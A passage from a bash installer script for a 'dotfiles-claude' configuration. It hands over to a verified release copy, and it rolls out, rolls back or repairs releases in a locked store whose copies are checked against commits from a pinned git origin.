    return 0
  fi
  workspace_step
  handoff "$1" "$2"
}

# handoff <dir> <tag> — replace this process with the verified release's own
# copy of this script. `exec` keeps the pid, so the lock and the work directory
# stay this run's. -p, and the variables dropped, keep what the environment holds
# for a bash from running before the release's own code or changing how it is read:
# BASH_ENV, exported functions, SHELLOPTS. PATH, HOME and git's configuration are
# the caller's still, as ever (ORIGIN_NET_ENV).
#
# A signal between the exec and the moment put_into_effect has its trap set ends
# the run with nothing in effect changed; the lock, the staging and the work
# directory it leaves name a dead pid, or belong to one, and the next run that
# takes the lock removes them (store_lock, store_sweep).
handoff() {
  local dir="$1" tag="$2" from=clone clone='' f
  if [ "$HANDED" -eq 1 ]; then bad "a release that was handed over to does not hand over again"; return 0; fi
  if runs_from_release; then
    from=release
  elif [ -L "$CLAUDE_DIR" ]; then
    clone="$REPO_DIR"
    case "$clone" in
      *[[:cntrl:]]*)
        bad "$CLAUDE_DIR is still a symlink, and the path of this clone ($(skills_show "$clone")) holds a control character — rename the clone's directory, then re-run"
        return 0
        ;;
    esac
  fi
  if [ ! -x "$BASH" ] || ! clone_findings_write; then
    bad "$tag could not be handed over to: no bash at '$(show_text "$BASH")', or the run's work directory cannot be written — nothing was put into effect"
    return 0
  fi
  while IFS= read -r f; do export -fn "${f##* }"; done < <(declare -Fx)
  shopt -s execfail
  exec env -u BASH_ENV -u ENV -u SHELLOPTS -u BASHOPTS -u POSIXLY_CORRECT \
    "INSTALL_HANDOFF_STORE=$STORE" "INSTALL_HANDOFF_MODE=$MODE" "INSTALL_HANDOFF_TAG=$tag" \
    "INSTALL_HANDOFF_WORK=$RUN_WORK" "INSTALL_HANDOFF_DRY_RUN=$DRY_RUN" \
    "INSTALL_HANDOFF_NO_MCP=$((1 - DO_MCP))" "INSTALL_HANDOFF_FROM=$from" \
    "INSTALL_HANDOFF_CLONE=$clone" "INSTALL_HANDOFF_FINDINGS=${#CLONE_FINDINGS[@]}" \
    "$BASH" -p "$dir/$RELEASE_INSTALLER" --put-into-effect || true
  # A failed exec has dropped the traps.
  trap_exit
  bad "$tag could not be handed over to — nothing was put into effect"
}

# What workspace_step found, one line each, for the release's copy to count and
# list: in the run's work directory, their number with the handoff's state.
CLONE_FINDINGS_FILE='clone-findings'
clone_findings_write() {
  local f
  : >"$RUN_WORK/$CLONE_FINDINGS_FILE" || return 1
  for f in ${CLONE_FINDINGS[@]+"${CLONE_FINDINGS[@]}"}; do
    printf '%s\n' "${f//[[:cntrl:]]/ }" >>"$RUN_WORK/$CLONE_FINDINGS_FILE" || return 1
  done
}
clone_findings_read() {  # <how many>
  local f="$RUN_WORK/$CLONE_FINDINGS_FILE" line
  CLONE_FINDINGS=()
  [ -f "$f" ] && [ ! -L "$f" ] || return 1
  while IFS= read -r line; do CLONE_FINDINGS+=("${line//[[:cntrl:]]/ }"); done <"$f"
  [ "${#CLONE_FINDINGS[@]}" -eq "$1" ]
}

# --put-into-effect: the half of the release's own copy. What it is told
# (HANDOFF_VARS) is data: anything in it that is not what a run of install.sh
# leaves is refused, before anything is changed. It takes over the lock and the
# work directory only where they name this very process, which exec kept, so a run
# started by hand has neither. Then it verifies itself: its own directory is the
# staged or the stored copy of the named release, whose content, manifest and
# commit are what the starting half fetched from the pinned origin
# (release_verify_copy). What cannot be told from here is whether that half
# fetched it honestly: whoever can change the installer that is started can have
# it do anything, this check left out included (docs/security.md).
handoff_refuse() {
  echo "install.sh: --put-into-effect refused: $1. It is install.sh's own, run on a release that a rollout, a rollback, a repair or --check has just verified — nothing was changed" >&2
  exit 1
}
put_into_effect() {
  local name var value phys staged=0 rc=0 cur='' commit url why
  HANDED=1
  [ -n "$HO_STORE" ] || handoff_refuse "it was not started by such a run"
  for name in $HANDOFF_VARS; do
    var="HO_$name"
    value="${!var}"
    [ "${#value}" -le 4096 ] || handoff_refuse "its $name is too long"
    case "$value" in *[[:cntrl:]]*) handoff_refuse "its $name holds a control character" ;; esac
  done
  case "$HO_MODE" in release|rollback|repair|check) MODE="$HO_MODE" ;; *) handoff_refuse "it names no mode" ;; esac
  case "$HO_DRY_RUN$HO_NO_MCP" in 00|01|10|11) DRY_RUN="$HO_DRY_RUN" DO_MCP=$((1 - HO_NO_MCP)) ;; *) handoff_refuse "a flag of it is neither 0 nor 1" ;; esac
  case "$HO_FINDINGS" in ''|*[!0-9]*|?????*) handoff_refuse "its FINDINGS is no number" ;; esac
  case "$HO_FROM:$HO_CLONE" in
    clone:|release:|clone:/*) CLONE_DIR="$HO_CLONE" ;;
    *) handoff_refuse "it does not say where the run was started" ;;
  esac
  release_name_ok "$HO_TAG" || handoff_refuse "it names no release"
  RELEASE_TAG="$HO_TAG"

  # The store, judged as in every other run; the run's lock and work directory.
  store_resolve && store_secure && [ -d "$STORE" ] || handoff_refuse "it names no usable release store"
  case "$HO_WORK" in
    "$STORE"/.install-work.*/*) handoff_refuse "its work directory is not a run's" ;;
    "$STORE"/.install-work.*) ;;
    *) handoff_refuse "its work directory is not a run's" ;;
  esac
  [ -d "$HO_WORK" ] && [ ! -L "$HO_WORK" ] && [ "$(cat "$HO_WORK/owner" 2>/dev/null)" = "$$" ] \
    || handoff_refuse "its work directory is not this run's"
  if [ "$MODE" != check ] && [ "$DRY_RUN" -eq 0 ]; then
    [ -d "$STORE/.lock" ] && [ ! -L "$STORE/.lock" ] && [ "$(cat "$STORE/.lock/pid" 2>/dev/null)" = "$$" ] \
      || handoff_refuse "this run does not hold the lock on the release store"
    LOCK_HELD=1 APPLY=1
  fi
  RUN_WORK="$HO_WORK" ORIGIN_GITDIR="$HO_WORK/origin.git"
  # From here an end of the run cleans up what the starting half left.
  trap_exit
  export "TMPDIR=$RUN_WORK/tmp" "CLAUDE_CODE_TMPDIR=$RUN_WORK/tmp"
  [ -d "$TMPDIR" ] && [ -d "$ORIGIN_GITDIR" ] && [ ! -L "$ORIGIN_GITDIR" ] \
    || handoff_refuse "its work directory does not hold what was fetched from origin"
  clone_findings_read "$HO_FINDINGS" || handoff_refuse "what the clone's git wiring lacks was not passed on"

  # This copy: staged by a rollout, or the store's own of the release it names.
  phys="$(cd -P "$REPO_DIR" 2>/dev/null && pwd)" || phys=''
  if [ "$phys" = "$STORE_PHYS/releases/$RELEASE_TAG" ]; then
    :
  elif [ "$MODE" = release ] && [ "$DRY_RUN" -eq 1 ] && [ "$phys" = "$STORE_PHYS/${RUN_WORK##*/}/$DRY_STAGE" ]; then
    staged=1
  elif [ "$MODE" = release ] && [ "$DRY_RUN" -eq 0 ] && [ "${phys%/*}" = "$STORE_PHYS" ]; then
    case "${phys##*/}" in .staging.*) staged=1 STAGE="$phys" ;; *) handoff_refuse "this copy is not a staged release" ;; esac
  else
    handoff_refuse "this copy is not that release's in the store"
  fi
  [ "$INSTALL_SELF_REL" = "$RELEASE_INSTALLER" ] || handoff_refuse "this copy is not a release's $RELEASE_INSTALLER"
  LINK_ROOT="$STORE/current" SRC_DIR="$REPO_DIR"
  self_command "$HO_FROM"
  release_pointer current || rc=$?
  [ "$rc" -ne 0 ] || cur="$REL_TAG"
  case "$MODE:$staged" in
    release:1) [ "$rc" -le 1 ] && [ "$cur" != "$RELEASE_TAG" ] || handoff_refuse "the release in effect changed meanwhile" ;;
    rollback:0)
      [ -n "$cur" ] && [ "$cur" != "$RELEASE_TAG" ] && release_pointer previous && [ "$REL_TAG" = "$RELEASE_TAG" ] \
        || handoff_refuse "$RELEASE_TAG is not the previous release"
      ;;
    *) [ "$cur" = "$RELEASE_TAG" ] || handoff_refuse "$RELEASE_TAG is not the release in effect" ;;
  esac

  # And it is the release: as fetched from the origin that is pinned. A re-rollout
  # of the release in effect may find another origin in its manifest, and records
  # the pinned one (release_record_origin).
  commit="$(jq -r '.commit // empty' "$SRC_DIR/$RELEASE_MANIFEST" 2>/dev/null)" || commit=''
  url="$(jq -r '.origin // empty' "$SRC_DIR/$RELEASE_MANIFEST" 2>/dev/null)" || url=''
  origin_pin_read || handoff_refuse "no usable origin is pinned"
  [ -n "$commit" ] && [ "$(fresh_git rev-parse -q --verify "refs/tags/$RELEASE_TAG^{commit}" 2>/dev/null)" = "$commit" ] \
    || handoff_refuse "this copy was not exported from the commit the pinned origin publishes as $RELEASE_TAG"
  [ "$url" = "$ORIGIN_URL" ] || [ "$MODE:$staged" = release:0 ] || handoff_refuse "this copy was recorded under another origin than the pinned one"
  why="$(release_verify_copy "$SRC_DIR" "$RELEASE_TAG")" || handoff_refuse "this copy of $RELEASE_TAG $why"

  refuse_source_overrides
  if [ "$MODE" = check ]; then
    CHECK_TAG="$RELEASE_TAG" CHECK_DIR="$SRC_DIR" CHECK_STATE=verified CHECK_WHY="$why" REL_PUB_ORIGIN="$url"
    check_projection
    return $?
  fi
  if [ "$fail" -eq 0 ]; then
    case "$MODE:$staged" in
      release:1) put_rollout "$cur" "$commit" ;;
      rollback:0) put_rollback "$cur" ;;
      *) put_repair ;;
    esac
  fi
  [ "$fail" -ne 0 ] || deprecation_notice
  run_summary
}

# The staging directory of a rollout's dry run, inside its work directory: it
# holds no lock, and a staging directory in the store is any locked run's to sweep.
DRY_STAGE='staging'

# stored_commit <tag> — print the commit the store's copy of release <tag> records
# that it was exported from; 1 when its manifest gives none that can be compared.
stored_commit() {
  local LC_ALL=C d="$STORE/releases/$1" c
  [ ! -L "$d" ] && [ ! -L "$d/$RELEASE_MANIFEST" ] && [ -f "$d/$RELEASE_MANIFEST" ] || return 1
  c="$(jq -r '.commit | strings' "$d/$RELEASE_MANIFEST" 2>/dev/null)" || return 1
  case "${#c}:$c" in *:*[!0-9a-f]*) return 1 ;; 40:*|64:*) printf '%s' "$c" ;; *) return 1 ;; esac
}

# moved_aside <tag> — is the store's copy of release <tag> missing, and one of
# exactly that tag aside, as a run leaves it that was killed while it replaced it?
# store_sweep, which puts it back, tells the tag the same way.
moved_aside() {
  local p name
  [ ! -e "$STORE/releases/$1" ] && [ ! -L "$STORE/releases/$1" ] || return 1
  for p in "$STORE"/.retired.*; do
    [ -d "$p" ] && [ ! -L "$p" ] || continue
    name="${p##*/}" name="${name#.retired.}"
    [ "${name%.*}" != "$1" ] || return 0
  done
  return 1
}

# --release <tag>, the starting half: verify it is published, export it into a
# staging directory in the store with its manifest, and seal it. (The release in
# effect is not exported again: its stored copy is verified and repaired.)
rollout() {
  local tag="$RELEASE_TAG" rc=0 cur='' curdir='' built why other stage
  say "== Release $tag =="
  release_verify_tag "$tag" || return 0
  if [ "$STORE_ABSENT" -eq 1 ]; then
    rehearse_first_rollout "$tag"
    workspace_step
    deprecation_notice
    return 0
  fi
  ok "$tag is published: on origin ($(origin_show "$ORIGIN_URL"), the pinned one) at $REL_COMMIT, reachable from its default branch"
  release_pointer current || rc=$?
  case "$rc" in
    0) cur="$REL_TAG" curdir="$REL_DIR" ;;
    1) ;;
    *) bad "$REL_WHY — a rollout cannot build on this store; resolve by hand"; return 0 ;;
  esac
  if other="$(release_case_collision "$tag")"; then
    bad "'$tag' differs only in letter case from the release $other in the store — on a case-insensitive filesystem they are one directory, so rolling it out would replace $other; refused"
    return 0
  fi

  # The store's copy is the second witness of what the tag named: the only one a
  # release's own copy has (SR-69). A dry run puts none back that is moved aside
  # (SR-73); a rollback and a repair are refused then, their pointer leads nowhere.
  if [ "$DRY_RUN" -eq 1 ] && moved_aside "$tag"; then
    bad "the store's copy of $tag, which origin's tag is compared with, was moved aside by a run that was to replace it and did not finish — a dry run changes nothing, so $tag was not judged; a run that is no dry run puts the copy back first"
    return 0
  fi
  if [ -e "$STORE/releases/$tag" ] || [ -L "$STORE/releases/$tag" ]; then
    if ! built="$(stored_commit "$tag")"; then
      if [ "$cur" = "$tag" ]; then
        bad "the store's copy of $tag, the release in effect, names no commit it was exported from — roll out another release, then $tag again (it is then exported afresh)"
        return 0
      fi
      warn "the store's copy of $tag names no commit it was exported from, so whether origin's tag was moved since cannot be told — it is replaced by what origin publishes now"
    elif [ "$built" != "$REL_COMMIT" ]; then
      bad "the store's copy of $tag was exported from $built, but origin's tag $tag now names $REL_COMMIT — a published release does not move, so it is refused, and the stored copy is kept. Find out who moved the tag; roll out another release, or this one once its tag is put back (other content is published under a new tag)"
      return 0
    fi
  fi

  if [ "$cur" = "$tag" ]; then
    if ! why="$(release_verify_copy "$curdir" "$tag")"; then
      bad "the store's copy of $tag $why — roll out another release, then $tag again (it is then exported afresh)"
      return 0
    fi
    ok "$why"
    say "  $tag is already in effect — repairing its installation"
    say ""
    hand_over "$curdir" "$tag"
    return 0
  fi

  if ! command -v perl >/dev/null 2>&1; then
    bad "perl is not on PATH — it exports the release and replaces the current-release link with one rename(2); nothing was changed"
    return 0
  fi
  if [ "$DRY_RUN" -eq 1 ]; then
    stage="$RUN_WORK/$DRY_STAGE"
    mkdir "$stage" || { bad "could not create a staging directory in $RUN_WORK"; return 0; }
  else
    STAGE="$(mktemp -d "$STORE/.staging.XXXXXX")" || { STAGE=''; bad "could not create a staging directory in $STORE"; return 0; }
    stage="$STAGE"
  fi
  chmod 755 "$stage"
  release_export "$REL_COMMIT" "$stage" "$tag" || return 0
  # Sealed as a whole already here: the copy judges itself before it is moved.
  chmod a-w "$stage" || { bad "could not seal the export of $tag read-only"; return 0; }
  [ "$DRY_RUN" -eq 1 ] || ok "exported $tag from origin's objects, fetched into a fresh repository (no clone object, filter or attribute used), read-only, and verified it against its tree ($REL_TREE)"
  hand_over "$stage" "$tag"
}

# --release <tag>, the release's half: judge the machine (preflight, which also
# renders the settings), move this copy into releases/, then switch (see The
# switch above). Everything before the commit point leaves the release in effect
# whole. This copy runs from the directory it moves: nothing after the move reads
# by the old path, and bash reads the rest of this file through its open
# descriptor.
put_rollout() {  # <release in effect, or nothing> <commit>
  local tag="$RELEASE_TAG" cur="$1" dest="$STORE/releases/$RELEASE_TAG" retired=''
  SRC_LABEL="release $tag"
  if ! preflight; then
    if [ "$DRY_RUN" -eq 1 ]; then
      say "  a rollout of $tag would be refused — the release in effect is unchanged (${cur:-none})"
    else
      say "  rollout of $tag refused — the release in effect is unchanged (${cur:-none})"
    fi
    return 0
  fi
  if [ "$DRY_RUN" -eq 1 ]; then
    act "export $tag ($2) into $dest"
    act "point $STORE/current at releases/$tag${cur:+ (previous: $cur)}"
    say ""
    return 0
  fi
  ok "preflight: $tag can be put into effect on this machine (its settings are rendered)"

  # Into the store; nothing is in effect from it yet. A stale releases/<tag>
  # (an earlier rollout of it that is not current — `previous`, say) is
  # replaced by this export: moved aside first, and PUT BACK when the export
  # cannot take its place (CR-14, R28), so `previous` never dangles; a run
  # killed in between leaves it aside, and the next run's store_sweep puts it
  # back. A sealed release is made writable only to be moved, and the new copy
  # is sealed once it is in place (SR-20, release_open).
  release_open "$tag" || return 0
  if [ -e "$dest" ] || [ -L "$dest" ]; then
    retired="$STORE/.retired.$tag.$$"
    if ! mv "$dest" "$retired"; then
      release_close "$tag" || true
      bad "could not move the stale $dest aside — it is unchanged"
      return 0
    fi
  fi
  if ! chmod u+w "$STAGE" || ! mv "$STAGE" "$dest"; then
    bad "could not move the staged $tag into $STORE/releases — nothing was put into effect"
    if [ -n "$retired" ]; then
      if mv "$retired" "$dest"; then
        say "  the earlier releases/$tag is back in place"
      else
        bad "could not put the earlier $dest back from $retired — the next run puts it back (or move it back by hand)"
      fi
    fi
    release_close "$tag" || true
    return 0
  fi
  STAGE='' REPO_DIR="$dest" SRC_DIR="$dest"
  release_close "$tag" || { bad "could not seal $dest read-only"; return 0; }
  [ -z "$retired" ] || remove_tree "$retired"

  switch_begin "$tag" "$cur" || return 0
  apply_pass
  switch_end || return 0
  machine_steps
}

# --rollback: put `previous` back — only while it is still published at the
# pinned origin, the one its manifest records (SR-15), and re-verified against its manifest
# and that commit as origin holds it (R5, SR-5, SR-16); then the same switch as
# a rollout, by that release's own copy (put_rollback).
rollback() {
  local rc=0 cur prev prevdir why
  release_pointer current || rc=$?
  if [ "$rc" -ne 0 ]; then
    bad "no release is in effect to roll back from${REL_WHY:+ ($REL_WHY)}"
    return 0
  fi
  cur="$REL_TAG"
  rc=0
  release_pointer previous || rc=$?
  if [ "$rc" -ne 0 ]; then
    bad "there is no previous release to roll back to${REL_WHY:+ ($REL_WHY)}"
    return 0
  fi
  prev="$REL_TAG" prevdir="$REL_DIR"
  if [ "$prev" = "$cur" ]; then
    bad "the previous release is the one in effect ($cur) — there is nothing to roll back to"
    return 0
  fi
  if ! release_published "$prevdir" "$prev"; then
    bad "the previous release $prev $REL_PUB_WHY — it cannot be put back"
    return 0
  fi
  if ! why="$(release_verify_copy "$prevdir" "$prev")"; then
    bad "the previous release $prev $why — it cannot be put back"
    return 0
  fi
  say "== Rollback: $cur → $prev =="
  ok "$why"
  if ! command -v perl >/dev/null 2>&1; then
    bad "perl is not on PATH — it replaces the current-release link with one rename(2); nothing was changed"
    return 0
  fi
  hand_over "$prevdir" "$prev"
}

put_rollback() {  # <release in effect>
  local prev="$RELEASE_TAG" cur="$1"
  if ! preflight; then
    say "  rollback to $prev refused — the release in effect is unchanged ($cur)"
    return 0
  fi
  if [ "$DRY_RUN" -eq 1 ]; then
    act "point $STORE/current at releases/$prev (previous: $cur)"
    say ""
    apply_pass
    return 0
  fi
  switch_begin "$prev" "$cur" || return 0
  apply_pass
  switch_end || return 0
  machine_steps
}

# A plain run: repair the installation of the release in effect — only while it
# is still published at the pinned origin, the one its manifest records (SR-15), re-verified
# against its manifest and that commit first (SR-5, SR-16). It never installs
# the workspace it runs from — with no release in effect it refuses.
repair() {
  local rc=0 why
  release_pointer current || rc=$?
  case "$rc" in
    0) ;;
    1)
      bad "no release is in effect on this machine ($STORE/current is missing) — roll one out first: $SELF_CMD --release <tag>. A plain run repairs the release in effect; it never installs the workspace it runs from ($(show_text "$REPO_DIR"))."
      return 0
      ;;
    *) bad "$REL_WHY — resolve by hand, then roll a release out"; return 0 ;;
  esac
  if [ -L "$CLAUDE_DIR" ]; then
    bad "$CLAUDE_DIR is still a symlink (the layout before releases) — $(migrate_advice)"
    return 0
  fi
  if ! release_published "$REL_DIR" "$REL_TAG"; then
    bad "the release in effect, $REL_TAG, $REL_PUB_WHY — it is not repaired: roll out a published release"
    return 0
  fi
  if ! why="$(release_verify_copy "$REL_DIR" "$REL_TAG")"; then
    bad "the release in effect, $REL_TAG, $why — its copy in the store is not trusted: roll out another release, then $REL_TAG again (it is then exported afresh)"
    return 0
  fi
  say "== Repair: release in effect $REL_TAG$(runs_from_release || printf ' (the workspace %s is not installed)' "$(show_text "$REPO_DIR")") =="
  ok "$why"
  say ""
  hand_over "$REL_DIR" "$REL_TAG"
}

# The release's half of a repair, and of a rollout of the release in effect.
put_repair() {
  if ! preflight; then
    say "  repair of $RELEASE_TAG refused — nothing was changed"
    return 0
  fi
  [ "$MODE" != release ] || release_record_origin "$SRC_DIR" "$RELEASE_TAG" || return 0
  apply_pass
  settings_settle
  machine_steps
}

# The clone's own git-hooks wiring (AB#523/AB#706), once the release is verified
# and before it is handed over to: a release's copy has no clone. It describes the
# workspace, not the harness in effect, so it never decides WHICH release is in
# effect, nor keeps one from it — but a wiring install.sh refuses (a real hook it
# will not shadow, an override it cannot write over, a write git refuses) is a
# failure of this run, never a warning: the run exits non-zero with the summary,
# which names the release in effect and says whose the problems are
# (run_summary). They are kept apart from the run's own failures for that; there
# are none of those yet where this is called.
CLONE_FINDINGS=()
WORKSPACE_JUDGED=0
workspace_step() {
  [ -e "$REPO_DIR/.git" ] || return 0
  WORKSPACE_JUDGED=1
  if clone_git_answers; then
    install_git_hooks
  else
    bad "this clone's git wiring was neither judged nor changed: $(clone_stuck_why)"
  fi
  CLONE_FINDINGS=(${failures[@]+"${failures[@]}"})
  failures=() fail=0
}

# self_command <clone|release> — SELF_CMD, by where the Operator started the run.
# For a release's own copy it is the one at <store>/current; with nothing in effect,
# the copy that was started. One that was handed over to may lie in a staging
# directory that is gone when the run ends, so it names `current` always: it prints
# a command only once that is made (CR-54, deprecation_notice).
self_command() {
  local path="$STORE/current/$RELEASE_INSTALLER"
  SELF_CMD="bash $RELEASE_INSTALLER"
  [ "$1" = release ] || return 0
  [ "$HANDED" -eq 1 ] || { [ -n "$STORE" ] && [ -L "$STORE/current" ]; } || path="$REPO_DIR/$RELEASE_INSTALLER"
  SELF_CMD="bash $(shell_path "$path")"
}

# run_summary — the end of a rollout, a rollback or a repair, in either half.
run_summary() {
  local own="${#failures[@]}" clone="${#CLONE_FINDINGS[@]}"
  if [ "$((own + clone))" -ne 0 ]; then
    say "install FAILED ($((own + clone)) problem(s)) — release in effect: $(current_or_none):"
    printf '  - %s\n' ${failures[@]+"${failures[@]}"} ${CLONE_FINDINGS[@]+"${CLONE_FINDINGS[@]}"}
    if [ "$own" -eq 0 ]; then
      say "  The $MODE step itself reported no problem; every problem above is this clone's git wiring, and nothing there was clobbered — resolve it, then re-run (see: bash scripts/install.sh --check-workspace)."
    elif [ "$clone" -ne 0 ]; then
      say "  Of these the last $clone are this clone's git wiring, not the $MODE step's (see: bash scripts/install.sh --check-workspace)."
    fi
    return 1
  fi
  if [ "$DRY_RUN" -eq 1 ]; then
    say "dry run — nothing was changed."
  else
    say "Done — release in effect: $(current_or_none). Verify with: $SELF_CMD --check"
  fi
}

# ── Main ──────────────────────────────────────────────────────────────────────
main() {
  if [ "$MODE" = print-projection ]; then
    print_projection
    return 0
  fi
  if [ "$MODE" = put-into-effect ]; then
    put_into_effect
    return $?
  fi

  local label="$MODE" open rc=0
  [ "$DRY_RUN" -eq 0 ] || label="$MODE, dry run"
  say "dotfiles-claude install ($label)"
  if runs_from_release; then
    say "  installer: $(show_text "$REPO_DIR") (a release's own copy)"
  else
    say "  workspace: $(show_text "$REPO_DIR")"
  fi
  say "  runtime:   $CLAUDE_DIR"

  # --check's are the release's own to report, or the unjudged check's (below).
  [ "$MODE" = check ] || refuse_source_overrides

  if [ "$MODE" = check-workspace ]; then
    say ""
    check_workspace
    return $?
  fi

  store_resolve || true
  say "  store:     ${STORE:-(none)}"
  say ""
  LINK_ROOT="$STORE/current"
  ! runs_from_release || self_command release
  [ -z "$STORE" ] || store_secure || true

  if [ "$MODE" = set-origin ]; then
    [ "$fail" -ne 0 ] || { trap_exit; set_origin; }
    if [ "$fail" -ne 0 ]; then
      say "the origin was not pinned (${#failures[@]} problem(s)):"
      printf '  - %s\n' "${failures[@]}"
      return 1
    fi
    [ "$DRY_RUN" -eq 0 ] || say "dry run — nothing was changed."
    return 0
  fi

  if [ "$MODE" = check ]; then
    # The check fetches the release in effect from the pinned origin into a fresh
    # repository in a work directory inside the store (run_work, never
    # $TMPDIR: SR-23); it goes when the check ends, however it ends. Without
    # one the check fails and judges no release; it still names what needs no
    # temp file to be seen (an artifact that resolves into a workspace). Without
    # a pin nothing is made in the store at all; a missing store is work_begin's
    # to name.
    trap release_cleanup EXIT
    [ -z "$STORE" ] || { { [ ! -d "$STORE" ] || release_origin_url; } && work_begin; } || true
    check_verify
    if [ "$CHECK_STATE" = verified ] && [ "$fail" -eq 0 ]; then
      CHECK_UNJUDGED="$(release_protocol_problem "$CHECK_DIR")" || rc=$?
      if [ "$rc" -eq 0 ]; then
        handoff "$CHECK_DIR" "$CHECK_TAG"
      else
        CHECK_UNJUDGED="$CHECK_UNJUDGED — $(protocol_way_out "$CHECK_TAG" "$rc")"
      fi
    fi
    refuse_source_overrides
    check_projection
    return $?
  fi

  # The mode drivers record a refusal with bad() and return 0, so errexit stays
  # live inside them (an unexpected failure still aborts — and the EXIT trap
  # undoes a switch it interrupted) and this verdict is still reached for an
  # expected one. A run that writes holds the store's lock throughout (R6) and
  # first finishes or drops a switch a killed run left behind. Every run has its
  # work directory in the store, or is refused, before its driver starts — but
  # for a rollout's dry run with no store: REQ-477 has it report what the rollout
  # would do, and it can without making a file (rehearse_first_rollout). The pin
  # is read before anything is made in the store, and again under the lock: a
  # --set-origin may have run in between.
  if [ "$fail" -eq 0 ]; then
    trap_exit
    if [ "$DRY_RUN" -eq 0 ] && { [ "$MODE" = release ] || [ -d "$STORE" ]; }; then
      release_origin_url && store_prepare && store_lock && release_origin_url \
        && work_begin && store_sweep && journal_recover || true
    elif [ "$MODE" = release ] && [ ! -e "$STORE" ] && [ ! -L "$STORE" ]; then
      STORE_ABSENT=1
    else
      { [ ! -d "$STORE" ] || release_origin_url; } && work_begin || true
      if open="$(release_left_open)"; then
        warn "an interrupted run left release $open open for writing: a run that is no dry run seals it again first"
      fi
    fi
  fi
  [ "$fail" -ne 0 ] || [ "$STORE_ABSENT" -eq 1 ] || clone_origin_warn
  # A driver that hands over does not come back: what is below it is reached for
  # a refusal, and for the dry run before any store exists.
  if [ "$fail" -eq 0 ]; then
    case "$MODE" in
      release)  rollout ;;
      rollback) rollback ;;
      *)        repair ;;
    esac
  fi
  if [ "$WORKSPACE_JUDGED" -eq 0 ] && [ -e "$REPO_DIR/.git" ]; then
    say "(this clone's git wiring was not judged: the $MODE step failed — see: bash scripts/install.sh --check-workspace)"
  fi
  run_summary
}

# Run main only when executed, not when sourced, so tests can source this file
# and call individual functions (e.g. read_env_value) without running an install.
#
# CAVEAT: source it with NO ARGUMENTS. The argument parser above runs at source
# time regardless of this guard, so `source install.sh --check` still sets MODE,
# and an unrecognised argument still calls `exit 2` — which, when sourced, exits
# the CALLING shell. Sourcing is a test affordance, not a general API.
if [ "${BASH_SOURCE[0]}" = "${0}" ]; then
  main
  exit $?
fi
